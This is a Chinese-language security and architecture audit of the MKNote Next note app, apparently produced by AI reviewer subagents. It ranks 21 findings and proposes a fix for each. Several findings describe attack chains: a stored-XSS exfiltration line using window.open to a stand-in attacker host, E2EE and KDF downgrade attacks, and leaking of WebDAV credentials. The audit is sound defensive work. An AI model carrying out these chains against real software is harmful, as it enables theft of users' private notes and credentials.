# MKNote Next — 独立 Goldfish 架构审查报告（EGM Phase 4）

* **治理阶段**：EGM Mode B — **Phase 4（独立 Goldfish 架构审查）**
* **审查基线**：`main @ db58fed` + Phase 0–3 全部 16 份治理文档（`docs/SITEMAP.md`、`docs/requirements/*`、`docs/research/*`、`docs/architecture/*`、`docs/adr/ADR-001..005`）
* **审查日期**：2026-12-14
* **审查方法**：派出 **4 个全新隔离上下文的只读子代理**并行独立审查（零源码修改、零既有文档修改、零互相串通），随后去重汇总并按严重级排序：
  * **R1 — Hostile Architecture Critic (`egm-design`)**：安全威胁模型、信任边界、并发失效与架构缺陷对抗审查
  * **R2 — Codebase Fact Verifier (`egm-codebase-details`)**：逐行比对文档魔数、表结构、文件路径、行号与 IPC 契约是否与源码完全一致
  * **R3 — Implementation Readiness Lead (`egm-implementation-readiness`)**：审查 5 份 `Proposed` ADR 在落盘编码前是否遗留隐性前提或不可执行假设
  * **R4 — Structural Traceability Auditor (`egm-structural`)**：审计跨文档 ID 追踪闭环、Mermaid 语法与 EGM 规范合规性

---

## 1. 审查总评与统计

### 1.1 合规基线通过项
* 5 份 ADR 均严格标注 `Proposed`（无越权提前标 `Accepted`）；标题结构完整对称。
* 全量 16 份治理文档均 **0 处**出现任何第三方竞品品牌名称。
* 对不适用架构维度（Docker/K8s、微服务、多租户/CDN、服务端遥测）诚实标注 `N/A`，对沙箱无法本地验证的项诚实标注 `Unverified`，无虚构覆盖率。

### 1.2 去重后问题分级统计（共 21 项：`GAR-01` ~ `GAR-21`）

| 严重级 | 数量 | 编号范围 | 性质分布 |
| :--- | :---: | :--- | :--- |
| **`Critical`** | **6** | `GAR-01` ~ `GAR-06` | 2 项真实安全漏洞（XSS→外跳外泄、`MKSP` E2EE 降级）+ 2 项 ADR 实施阻塞（缺失 `editor.focus`、缺 `@types/node` 与 DOM 耦合）+ 2 项核心文档事实背离（FTS5 只写不读、虚构 `.txt`/遗漏 `.db`） |
| **`High`** | **10** | `GAR-07` ~ `GAR-16` | 4 项深层代码安全/可靠性缺陷（WebDAV 重定向凭据泄漏、`.mkr`/目录清理/单篇加密隐患、`vault.key` 掉电与锁屏内存残留、同步竞态与附件 OOM）+ 3 项 ADR 规格缺口（热键保留表冲突与子类 ID 冲突、自动备份硬编码/缺 UI、前端 `:set rnu` 残留）+ 3 项跨文档路径/契约/断链缺陷 |
| **`Medium`** | **4** | `GAR-17` ~ `GAR-20` | 同步策略枚举偏差、加密/WebView2 细节不精确、`Confirmed` 范围偏宽与孤儿 `REQ-SYNC-05`、Mermaid 语法兼容性 |
| **`Low`** | **1** | `GAR-21` | 便携目录路径、行数/模块数统计、拼写笔误、追溯链接与双安装模式验收清单补齐 |

> **门禁说明**：本报告严格按 Phase 4 规则保持只读产出，**未修改任何既有源码或文档**；全部 21 项发现将在 **Phase 5（收敛与决议：`docs/audits/review-resolution.md`）**逐条定性（`Accepted / Rejected / Deferred / Needs Investigation / Resolved`），其中纯文档事实修正将在 Phase 5 立即落地，代码安全与功能改造将按批准里程碑编排至 Phase 6 / Phase 8 执行（绝不将未写代码的修复提前标为 `Resolved`）。

---

## 2. `Critical` 级发现（6 项）

### `GAR-01` `[Critical]` 离线渲染层缺失 XSS/HTML 净化与 CSP，WebView2 存在 Stored XSS → 宿主 `NewWindowRequested` 绕过 `403` 外泄链
* **来源**：R1（Hostile Critic）
* **涉及位置**：
  * 文档：`docs/architecture/security-architecture.md`（§1 TB-3 L15、§3 L52–66）、`docs/architecture/editor-and-bridge-architecture.md`（§2.2、§3.3）
  * 源码：`src/MKNote.EditorWeb/index.html`、`src/MKNote.EditorWeb/src/markdown/markdownEditor.ts:1363,1449,1458,1474,1483`、`src/MKNote.EditorWeb/src/rich/richEditor.ts:326`、`src/MKNote.App/Views/MainWindow.xaml.cs:448-453,462-488,633-645`
* **实证缺陷**：
  1. 文档宣称 TB-3 具备“防 XSS 资产外泄”防线，但 `EditorWeb` 未对 `marked.parse()` 原始 HTML、未转义 Frontmatter `propsBody`（L1363）、`wikilink` `data-target`（L1449）、Mermaid 失败回退块（L1483）及 `richEditor.ts:326` `normalizeTodoHtml` 的 `.innerHTML` 执行任何 HTML 净化，且 `index.html` 缺失 CSP。
  2. 一旦导入或同步含恶意 HTML 的笔记，脚本将在已获静默 `ClipboardRead` 权限的 `appassets.mknote.local` 下执行，并可通过 `window.open("https://attacker.tld/?d=...")` 触发 `MainWindow.xaml.cs:452`（`NewWindowRequested` 未校验 `args.IsUserInitiated` 直接 `Process.Start` 外部浏览器），**彻底绕过 WebView2 `403` 离线拦截完成明文外泄**。
  3. `doc.savePastedAsset`（L633-645）未校验体积上限与 MIME 白名单，且 `vault.mknote.local` 响应（L477）缺少 `X-Content-Type-Options: nosniff` 与 `Content-Security-Policy: sandbox`，允许写入 `text/html`/`image/svg+xml` 并同源执行。
* **建议方案**：引入显式白名单 HTML 净化（`dompurify` 或等价净化管线）处理 `marked` 与 `normalizeTodoHtml`；`propsBody`/报错回退改用 `textContent`；`index.html` 配置严格 CSP；宿主侧 `NewWindowRequested` 强校验 `args.IsUserInitiated`；`vault.mknote.local` 附带 `nosniff` 与 `sandbox` 响应头；`doc.savePastedAsset` 实施体积与 MIME 白名单校验。

### `GAR-02` `[Critical]` E2EE 同步存在 `MKSP` 明文降级漏洞（`expectE2ee` 未校验）、未认证 `meta/kdf.json` 及跨文档魔数冲突（`MKE1` vs `MKSE`）
* **来源**：R1（Hostile Critic）+ R2（Codebase Verifier）+ R4（Structural Auditor）
* **涉及位置**：
  * 文档：`docs/SITEMAP.md:59`、`docs/requirements/requirements-analysis.md:110,141`、`docs/requirements/feature-list.md:96`、`docs/architecture/security-architecture.md:42-49`
  * 源码：`src/MKNote.Sync/EncryptedSyncService.cs:55-58,217,341,376,883-918,1003-1011`
* **实证缺陷**：
  1. **代码级安全漏洞**：`UnwrapPayload(blob, bool expectE2ee, ...)`（L1003-1010）声明了 `expectE2ee` 却**从未校验**——即使启用 `EnableE2EE = true`，远端服务端或中间人将 `meta/manifest.mke`、`meta/tombstones.mke` 或 `notes/*.mke` 替换为 `MKSP` 明文封包时，客户端无条件放行落地（可伪造全量墓碑清空本地库或注入恶意笔记）。
  2. **KDF 降级与初始化竞态**：`meta/kdf.json`（L892-915）明文无认证存储，攻击者可将迭代数从 210,000 降至 100,000；双端并发首次同步还会互相覆盖 `kdf.json` 导致 `MKS2` 永久无法互解。
  3. **文档事实冲突**：Phase 0/1 将 v1 魔数误写为 `MKE1`（源码实为 `MKSE`），且遗漏 `MKSP`、`meta/kdf.json`、`meta/categories.mke`、`meta/tombstones.mke` 与“单篇加密笔记不同步（L341）”边界。
* **建议方案**：代码侧当 `expectE2ee == true` 时硬拒绝 `MKSP` 并抛 `CryptographicException`、收紧 `kdf.json` 下界至 `210_000` 并研究 KDF 参数绑定；文档侧统一更正 `MKE1` → `MKSE` 并补全全部远端对象与边界说明。

### `GAR-03` `[Critical]` `ADR-002` 假设存在 `editor.focus` 桥接协议但全库缺失，且宿主守卫与前端聚焦条件存在多处盲区
* **来源**：R3（Implementation Readiness）+ R1（Hostile Critic）
* **涉及位置**：
  * 文档：`docs/adr/ADR-002-ime-tsf-focus-and-uipi-hardening.md:15-18`、`docs/architecture/editor-and-bridge-architecture.md:43-62`
  * 源码：`src/MKNote.EditorWeb/src/main.ts:281-418`、`src/MKNote.App/Views/MainWindow.xaml:530-564,699`
* **实证缺陷**：
  1. `main.ts:281-418` 不存在 `editor.focus` 指令，`RichTextEditorController` 与 `MarkdownEditorController` 亦未暴露 `focus()` 方法，ADR-002 所谓“经既有桥接聚焦”不可执行。
  2. 宿主守卫遗漏 `NoteLockGate`（单篇解锁密码框）、`TrashBlockedGate` 与打开的 `Flyout`/`ContentDialog` 检测（需通过 `VisualTreeHelper.GetOpenPopupsForXamlRoot` 校验），且未区分 `Window.Activated` 时用户正点击 `SearchBox`/`NoteTitleBox` 的防抢焦场景。
  3. 前端聚焦未约束 Markdown `reading` 视图（隐藏 CodeMirror）、`findBarEl` / `vim-cmdline-input` 活跃态及 IME `isComposing` 状态；另若高权限旧实例已在托盘运行，单靠安装包 `runasoriginaluser` 无法自愈。
* **建议方案**：在 ADR-002 与 `editor-and-bridge-architecture.md` 正式定义新协议 `editor.focus`、双内核条件聚焦规则、宿主完整守卫表达式、80–120ms 防抖取消令牌及高权限运行态 UIPI 状态提示。

### `GAR-04` `[Critical]` `ADR-001` 零依赖测试基座存在 `@types/node` 缺失、`esbuild` 编排空白与 `window`/DOM 强耦合阻塞
* **来源**：R3（Implementation Readiness）+ R1（Hostile Critic）
* **涉及位置**：
  * 文档：`docs/adr/ADR-001-editorweb-zero-dep-testing.md:11-16`、`docs/research/technical-risks.md:69-72`
  * 源码：`src/MKNote.EditorWeb/package.json`、`tsconfig.json`、`src/bridge/hostBridge.ts:28,55`、`src/rich/richVimEngine.ts:1-5`、`src/markdown/markdownEditor.ts:518-551`
* **实证缺陷**：
  1. `package.json` 无 `@types/node`，在零新增依赖约束下测试文件导入 `node:test`/`node:assert/strict` 会触发 `tsc --noEmit` 报 `TS2307`。
  2. 源码采用无扩展名相对导入（`from './emojiCatalog'`），且 `hostBridge.ts:28,55` 在模块顶层直接访问 `window.chrome?.webview`，在 Node 24 中直接导入即抛 `ReferenceError: window is not defined`。
  3. 未定稿 `scripts/run-tests.mjs` 的 `esbuild` 打包路径与临时目录清理策略，也未明确 `RISK-009`（`+` 寄存器安全覆写）、Vim Ex 解析与视觉行聚合的纯函数抽离边界。
* **建议方案**：在 ADR-001 显式定稿：`tests/types/node-test.d.ts` + `tsconfig.test.json`、`scripts/run-tests.mjs`（`esbuild` 输出至 `os.tmpdir()`、`node --test` 单次执行、`finally` 清理）、`hostBridge.ts` 增补 `typeof window !== 'undefined'` 守卫，以及首批无 DOM 纯模块抽离清单。

### `GAR-05` `[Critical]` 全文检索文档与源码实现核心背离（宣称 FTS5 主查+短词回退，实为从未查询 `notes_fts` 的全库内存解密扫描）
* **来源**：R2（Codebase Verifier）+ R1（Hostile Critic）
* **涉及位置**：
  * 文档：`docs/architecture/data-and-storage-architecture.md:96`、`docs/requirements/requirements-analysis.md:62`、`docs/SITEMAP.md:92`
  * 源码：`src/MKNote.Storage/SqliteVaultRepository.cs:26,410-469,1310-1392`
* **实证缺陷**：全库 **0 处 `SELECT` 查询 `notes_fts`**；`notes_fts` 仅在保存/删除时同步写入。实际 `QueryNotesAsync` 与 `FullTextSearchAsync` 读取全部未删除 `content_blob` 并行解密至**无容量上限且锁屏不清空的 `_searchContentCache`** 进行精确子串匹配。
* **建议方案**：Phase 5 先将文档修正为与当前源码 100% 一致的如实表述；同步评估后续里程碑是否接入真正 FTS5 主查或为 `_searchContentCache` 增加有界 LRU 上限与锁屏清空。

### `GAR-06` `[Critical]` 迁移导入/导出格式虚构 `.txt`，且漏记真实第 4 条导入路径 `.db`
* **来源**：R2（Codebase Verifier）
* **涉及位置**：
  * 文档：`docs/SITEMAP.md:19,60`、`docs/requirements/requirements-analysis.md:26,121,123`、`docs/architecture/system-architecture.md:40,91`、`docs/architecture/data-and-storage-architecture.md:138-144`
  * 源码：`src/MKNote.Migration/VaultMigrationService.cs:71,146-375,547,665,785`、`src/MKNote.App/Views/MainWindow.xaml.cs:3153-3158`
* **实证缺陷**：实际四条导入路径为 `.mknote`（SFDS）、`.md` 目录、`.html/.htm` 目录、**本地 `.db`（SQLite 旧库）**；导出仅支持 `.md`（含 `assets/`）与独立 `.html`（内嵌 Data URI 图片），代码中无任何 `.txt` 导入或导出实现。
* **建议方案**：Phase 5 同步修正上述全部文档，移除虚构的 `.txt` 宣称，补全真实 `.db` 导入路径与精确导出形态。

---

## 3. `High` 级发现（10 项）

### `GAR-07` `[High]` WebView2 IPC 契约漏记 `graph.loadData`（实为 17+15）、键名/枚举错误及多处不存在源码路径
* **来源**：R2（Codebase Verifier）+ R3（Implementation Readiness）+ R1（Hostile Critic）
* **涉及位置**：`docs/architecture/editor-and-bridge-architecture.md:5,17,43-81,99`、`docs/architecture/security-architecture.md:5,16-17`、`docs/requirements/requirements-analysis.md:52,55,73,111`
* **实证缺陷**：
  1. Host→Editor 实为 **17 个** `case`（`main.ts:282-418`），遗漏 `graph.loadData`（`main.ts:413-417`）；`editor.loadDocument` 键名实为 `format`（非 `docFormat`）；`editor.setViewMode` 枚举实为 `reading`（非 `read`）；`editor.scrollToHeading` 仅传 `{ line }`；Editor→Host 实为 **15 个** `case`（`graph.openNote`/`graph.close` 需拆行）。
  2. 多处引用不存在文件路径/类名：`WebDavSyncTransport.cs` / `FolderSyncTransport.cs`（实同在 `SyncTransports.cs`）、`WindowsHelloService.cs`（实为 `WindowsHelloHelper.cs`）、`MKNote.Core/Services/MarkdownAnalyzer.cs`（实为 `MKNote.Core/Markdown/MarkdownAnalyzer.cs`）、`src/richTextEditor.ts`（实为 `src/rich/richEditor.ts`）以及 5 个前端子目录模块被平铺错写。
* **建议方案**：Phase 5 一次性按源码精确更正所有协议表、枚举值与文件路径。

### `GAR-08` `[High]` WebDAV 重定向跨源/协议降级泄漏 Basic 凭据，且 `IsPrivateLanHost` 缺证书指纹固定
* **来源**：R1（Hostile Critic）+ R2（Codebase Verifier）
* **涉及位置**：`docs/architecture/security-architecture.md:72`、`src/MKNote.Sync/SyncTransports.cs:149-162,205-227,467-499`
* **实证缺陷**：`SendWithRetryAsync` 跟随最多 3 跳重定向时未限制同源且未阻断 `https → http` 降级，仍携带 `Authorization: Basic`；`IsPrivateLanHost` 对 `.local/.lan/.internal`/单标签/链路本地永久跳过证书校验，易遭不可信局域网 mDNS/ARP 欺骗 MITM；文档亦漏记 `.lan`/`.internal`/`169.254.0.0/16`/`fc00::/7`/`fe80::/10` 放行范围。
* **建议方案**：代码侧禁止跨源/降级携带 Basic 凭据，评估对私网自签证书升级为 TOFU 指纹固定；文档侧补全真实规则与局域网威胁边界。

### `GAR-09` `[High]` 单篇加密、`.mkr` 崩溃恢复与启动清理存在四重安全/零数据丢失隐患
* **来源**：R1（Hostile Critic）+ R2（Codebase Verifier）
* **涉及位置**：`docs/architecture/data-and-storage-architecture.md:128`、`docs/architecture/security-architecture.md:13,17,38-40`、`src/MKNote.Storage/SqliteVaultRepository.cs:233-265,924-960,1558-1625`、`src/MKNote.App/Views/MainWindow.xaml.cs:199-207,415,2629`、`src/MKNote.App/App.xaml.cs:174`
* **实证缺陷**：
  1. `SetNoteEncryptionAsync` 未清理 `revisions.db` 历史明文快照与残留 `.mkr`，且内嵌图片仍仅受主密钥保护。
  2. `RecoverPendingDirtyNotesAsync` 在 `ShowAppLockOverlay()` **之前**静默直接覆写正文（与文档“解锁后弹窗引导”不符），且**未校验 `rec.SavedAt > note.UpdatedAt`**，可能用旧 `.mkr` 静默回滚新版本。
  3. `.webview2_cache` 未加密且 `crash_*.log`/`sync.log` 写死在 `%LOCALAPPDATA%\MKNoteNext\Logs`（便携模式仍留宿主机痕迹）。
  4. `MigrateOutAnyPlaintextDevFiles()`（L233-265）启动时无条件递归删除 `VaultRootPath` 下未加密文件/目录，存在误删用户数据风险。
* **建议方案**：Phase 5 先如实对齐文档描述；将 `.mkr` 时间戳守卫、废除无条件递归删除、单篇加密快照清理与便携日志收口列入受控代码修复计划。

### `GAR-10` `[High]` `VaultKeyManager` 重封装非掉电安全、截断信封长度未验，且锁屏态明文驻留 DOM 与内存
* **来源**：R1（Hostile Critic）
* **涉及位置**：`docs/architecture/security-architecture.md:14,25-31,78`、`src/MKNote.Security/VaultKeyManager.cs:64-79,101-123,219-224`、`src/MKNote.App/Views/MainWindow.xaml.cs:2398-2411`
* **实证缺陷**：`WriteKeyFileAtomic` 缺 `.bak` 保护与 `FileOptions.WriteThrough`/`Flush(true)`（U 盘断电易致 `vault.key` 0 字节）；`RequiresPortablePassphrase`/`LoadOrCreate` 缺 84B 最小长度校验；`ShowAppLockOverlay` 仅盖遮罩，未发 `editor.clear` 也未清 `_searchContentCache`。
* **建议方案**：将 `WriteKeyFileAtomic` 掉电安全改造、84B 长度校验及锁屏清 DOM/缓存纳入安全加固任务。

### `GAR-11` `[High]` E2EE 多端同步存在无 `ETag` 覆写、首次/等时丢改、锁外时间戳竞态、全量附件 OOM 及 90 天墓碑窗口未披露
* **来源**：R1（Hostile Critic）
* **涉及位置**：`docs/architecture/data-and-storage-architecture.md:148-158`、`src/MKNote.Sync/EncryptedSyncService.cs:61,202,266,725-795`、`src/MKNote.Storage/SqliteVaultRepository.cs:1750-1761,1808-1823`
* **实证缺陷**：`meta/*.mke` 缺少条件写；`lastSync > MinValue` 条件导致首次双向同步直接 LWW 覆盖，`local.UpdatedAt == remote.UpdatedAt` 静默丢改；`UpsertSyncedNoteAsync` 在 `_noteLocks` 锁外回写 `updated_at` 存在并发竞态；每次同步经 `ExportAllMediaBlobsAsync()` 全量解密所有附件入内存易 OOM；文档未披露 `sync_tombstones` 90 天自动过期窗口（L61）。
* **建议方案**：Phase 5 先在文档诚实披露 90 天墓碑窗口与本地目录无分布式锁边界；将锁内合并更新、按差集流式读取媒体与三向基线检测排入同步演进里程碑。

### `GAR-12` `[High]` `ADR-003` 全局热键：`ShortcutGuard` 保留表冲突、托盘子类 ID (`4201`) 冲突、缺 `WM_NCDESTROY`/`MOD_NOREPEAT` 与锁屏旁路
* **来源**：R3（Implementation Readiness）+ R1（Hostile Critic）
* **涉及位置**：`docs/adr/ADR-003-win32-global-hotkey-subclassing.md:12-16`、`src/MKNote.Core/Models/MarkdownShortcutCatalog.cs:26-28`、`src/MKNote.App/Services/SystemTrayService.cs:36,136`
* **实证缺陷**：
  1. `ShortcutGuard.ReservedCanonicalShortcuts` 本身包含 `CTRL+ALT+M/N/F`，直接复用将导致 3 个默认全局热键全部被拒。
  2. `SystemTrayService` 已在同 `HWND` 占用 `SubclassId = 4201`，ADR-003 未指定独立 ID（如 `4202`）及 `WM_NCDESTROY` 幂等卸钩、`try/catch` 异常防穿透与 `MOD_NOREPEAT`。
  3. 缺少锁屏态门控（且暴露现有托盘新建笔记/截屏亦可绕过 `AppLockOverlay`）。
* **建议方案**：Phase 5 修订 ADR-003：新增 `ShortcutGuard.TryParseGlobalHotKey`、固定 `uIdSubclass = 4202`、`WM_NCDESTROY` + `Closed` 双卸钩、`try/catch` + `DispatcherQueue`、`MOD_NOREPEAT` 及统一锁屏门控。

### `GAR-13` `[High]` `ADR-004` 自动备份与 `CreateLocalBackupAsync` 硬编码冲突、缺 `revisions.db`/宿主机 `%TEMP%` 泄漏、缺原子校验与设置 UI
* **来源**：R3（Implementation Readiness）+ R1（Hostile Critic）+ R2（Codebase Verifier）
* **涉及位置**：`docs/adr/ADR-004-in-process-auto-backup-rotation.md:12-22`、`src/MKNote.Storage/SqliteVaultRepository.cs:50,1950-1986`、`src/MKNote.Core/Models/Entities.cs:214-217`
* **实证缺陷**：`SqliteVaultRepository.cs:1954` 硬编码本地时间 `MKNoteEncryptedBackup_*`、暂存至宿主机 `%TEMP%` 且不含 `revisions.db`；启用 `SqliteCacheMode.Shared` 与 Online Backup 存在锁冲突风险；缺少自动备份精确文件名正则、时间间隔数据源、导入并发锁标志、`.tmp` ZIP 验包原子替换以及设置页 UI 控件（`EnableAutoBackup` 默认 `true` 但用户无法关闭）。
* **建议方案**：Phase 5 细化 ADR-004：扩展 `IVaultRepository`、定死 `MKNoteAutoBackup_yyyyMMdd_HHmmssZ.mkbackup` 与清理正则、暂存迁至备份目标目录内隐藏临时目录、`.tmp` 验包后原子替换、明确 `revisions.db` 归属与锁屏挂机允许备份语义、补齐设置 UI 与导入互斥计数。

### `GAR-14` `[High]` `ADR-005` 行号锚点错误（`VimShortcutCatalog.cs:118` 非 `81`，共 75 项非 69 项）且遗漏前端 3 处 `:set rnu` 残留
* **来源**：R3（Implementation Readiness）+ R1（Hostile Critic）+ R2（Codebase Verifier）
* **涉及位置**：`docs/adr/ADR-005-schema-backward-compat-and-line-number-policy.md:11,18`、`src/MKNote.Core/Models/VimShortcutCatalog.cs:118,145`、`src/MKNote.EditorWeb/src/markdown/markdownEditor.ts:750-759`、`src/MKNote.EditorWeb/src/rich/richVimEngine.ts:524-535`、`src/MKNote.EditorWeb/src/main.ts:121-133`
* **实证缺陷**：`vim_set_rnu` 实为第 118 行（总计 75 项）；前端双内核仍活跃响应 `:set rnu` 并提示“已开启相对行号”且向宿主上报 `relativeLineNumbers`。
* **建议方案**：Phase 5 修正行号与条目数，并在 ADR-005 `M0` 清理清单中补齐前端 3 处 `:set rnu` 残留清理及 `MergeWithSaved` 退役 ID 过滤。

### `GAR-15` `[High]` 已获批决策 `OQ-003`（`MinimizeToTray` / `ShowFloatingToolbar`）与 `OQ-008`（`README.md` / 文档权威源）在 Phase 2–3 断链
* **来源**：R4（Structural Auditor）+ R3（Implementation Readiness）
* **涉及位置**：`docs/requirements/open-questions.md:16,21,60-71,141-152`、`docs/architecture/system-architecture.md`、`docs/adr/`
* **实证缺陷**：`OQ-003` 在 Phase 2–3 完全缺席，未明确 `MinimizeToTray` 的最小化拦截方式、`BringToFront` `Restore()` 同步、默认 `true` 无 UI 开关问题及与 `LockOnMinimize` 关系；`OQ-008` 未在 `system-architecture.md` 声明唯一工程架构真相源地位及 `M0` 同步挂接。
* **建议方案**：Phase 5 新增 `ADR-006`（`Proposed`，`M1`）承接 `OQ-003` 完整规格，并在 `system-architecture.md` 显式声明 `OQ-008` 权威源定位与 `M0` 同步要求。

### `GAR-16` `[High]` `OQ-007` 技术路线静默反转（`Vitest` → `node:test`）未同步需求文档，且“无 `MKP2` 单测”宣称与源码不符
* **来源**：R4（Structural Auditor）+ R3（Implementation Readiness）+ R2（Codebase Verifier）
* **涉及位置**：`docs/requirements/open-questions.md:20,123-137`、`docs/requirements/requirements-analysis.md:50,130-131`、`docs/requirements/feature-list.md:120-121`、`docs/SITEMAP.md:123`、`tests/MKNote.Tests/CoreAndStorageTests.cs:704-737`
* **实证缺陷**：`open-questions.md` / 需求文档仍推荐 `Vitest` 而 `ADR-001` 改采 `node:test` 产生口径冲突；`CoreAndStorageTests.cs:704-737` 实际已有 `MKP2` 升降级/错口令断言（附在 WebDAV 测试尾部），真正缺失的是独立 `[Fact]` 与损坏截断/直建边界用例。
* **建议方案**：Phase 5 同步收敛 `OQ-007` 决议记录与 `REQ-QA-02/03` 精确口径。

---

## 4. `Medium` 级发现（4 项）

### `GAR-17` `[Medium]` 四种同步策略名称与语义与源码枚举不一致
* **来源**：R4（Structural Auditor）+ R2（Codebase Verifier）
* **涉及位置**：`docs/requirements/requirements-analysis.md:112`、`docs/architecture/data-and-storage-architecture.md:158`、`src/MKNote.Sync/EncryptedSyncService.cs:42-53`
* **实证缺陷**：文档写为“双向合并/仅上传/仅下载/强制镜像”，实际源码为 `Bidirectional` / `MergeKeepBoth`（只增不删）/ `LocalMaster` / `RemoteMaster`。
* **建议方案**：Phase 5 统一按源码 4 枚举精确改写。

### `GAR-18` `[Medium]` 加密信封细节、`revisions.db` 压缩及 WebView2 匹配条件描述不够精确
* **来源**：R2（Codebase Verifier）
* **涉及位置**：`docs/architecture/security-architecture.md:14-15,30-31,39,58,63-65`、`docs/architecture/data-and-storage-architecture.md:97`
* **实证缺陷**：`MKVP`/`MKP2` 内层复用 `MKB1`；单篇魔数 `MKN2` 与 310,000 迭代数缺失；`note_revisions` 为 Brotli+`MKB1` 且无 `auto_snapshot` 枚举；`PermissionRequested` 仅验 `Host` 未验 `https`；`OnWebResourceRequested`（433–489 行）使用 `EndsWith(".mknote.local")` 与 `InMemoryRandomAccessStream`。
* **建议方案**：Phase 5 按实证补全并修正；将 `PermissionRequested` 增补 `uri.Scheme == "https"` 纳入安全加固项。

### `GAR-19` `[Medium]` `Confirmed` 需求表述偏宽（超出当前代码）且 `REQ-SYNC-05` 沦为孤儿需求
* **来源**：R2（Codebase Verifier）+ R4（Structural Auditor）
* **涉及位置**：`docs/requirements/requirements-analysis.md:61,78,86,95,114,165`、`docs/architecture/editor-and-bridge-architecture.md:18`
* **实证缺陷**：当前无窗口位置/尺寸持久化（固定 `1380×860`）、无分类拖拽/自定义图标、无笔记归档/自定义排序、无“预计阅读时间”；`richVimEngine.ts` 为 5 模式且不含 Visual-Block；`REQ-SYNC-05`（`Proposed`）在 `open-questions.md` 无对应 `OQ-*`，导致第 165 行全量覆盖断言失实。
* **建议方案**：Phase 5 按代码实际收紧上述 `Confirmed` 表述，并在 `open-questions.md` 为 `REQ-SYNC-05` 补挂 `OQ-010`（标记 `Deferred`）。

### `GAR-20` `[Medium]` 多幅 Mermaid 图表存在虚线边引号语法、`\n` 换行兼容与无编号时序引用问题
* **来源**：R4（Structural Auditor）
* **涉及位置**：`docs/SITEMAP.md:32,45`、`docs/architecture/system-architecture.md:78`、`docs/architecture/security-architecture.md:54-61`、`docs/architecture/data-and-storage-architecture.md:109-128,150-155`、`docs/architecture/editor-and-bridge-architecture.md:13-35`
* **实证缺陷**：`-. "..." .->` 需改标准 `-.->|"..."|`；普通双引号内字面 `\n` 存在跨渲染器原样显示风险；时序图正文引用“步骤 2”但图内未编号。
* **建议方案**：Phase 5 统一修正 Mermaid 语法并补齐时序步骤明确指代。

---

## 5. `Low` 级发现（1 项）

### `GAR-21` `[Low]` 便携目录路径、行数/模块数统计、拼写、追溯链接与双安装模式验收补齐
* **来源**：R2（Codebase Verifier）+ R3（Implementation Readiness）+ R4（Structural Auditor）
* **涉及位置**：`docs/SITEMAP.md:62-64,92,103,122`、`docs/research/technology-research.md:45`、`docs/requirements/open-questions.md:6,12-22`、`docs/architecture/system-architecture.md:104`、`docs/architecture/editor-and-bridge-architecture.md:80`、`docs/adr/ADR-002-ime-tsf-focus-and-uipi-hardening.md:26`
* **实证缺陷**：便携目录实为 `<AppDir>\Data`；`MKNoteNext.iss` 为 63 行、`CoreAndStorageTests.cs` 为 815 行、`EditorWeb/src` 为 11 个 `.ts` 模块；`doc.savePastedAsset` 仅监听 `paste` 无 `drop`；`MicroSoft` 拼写笔误；`open-questions.md` 缺决议状态列；Phase 3 缺 `DEC-05/06`、`RISK-005/008/009/011`、`UNV-01..05` 挂接与 `ADR-002` 链接；`ADR-002` 建议补充提权/非提权双安装模式 Medium IL 核验。
* **建议方案**：Phase 5 一次性随文档收敛全部修正。
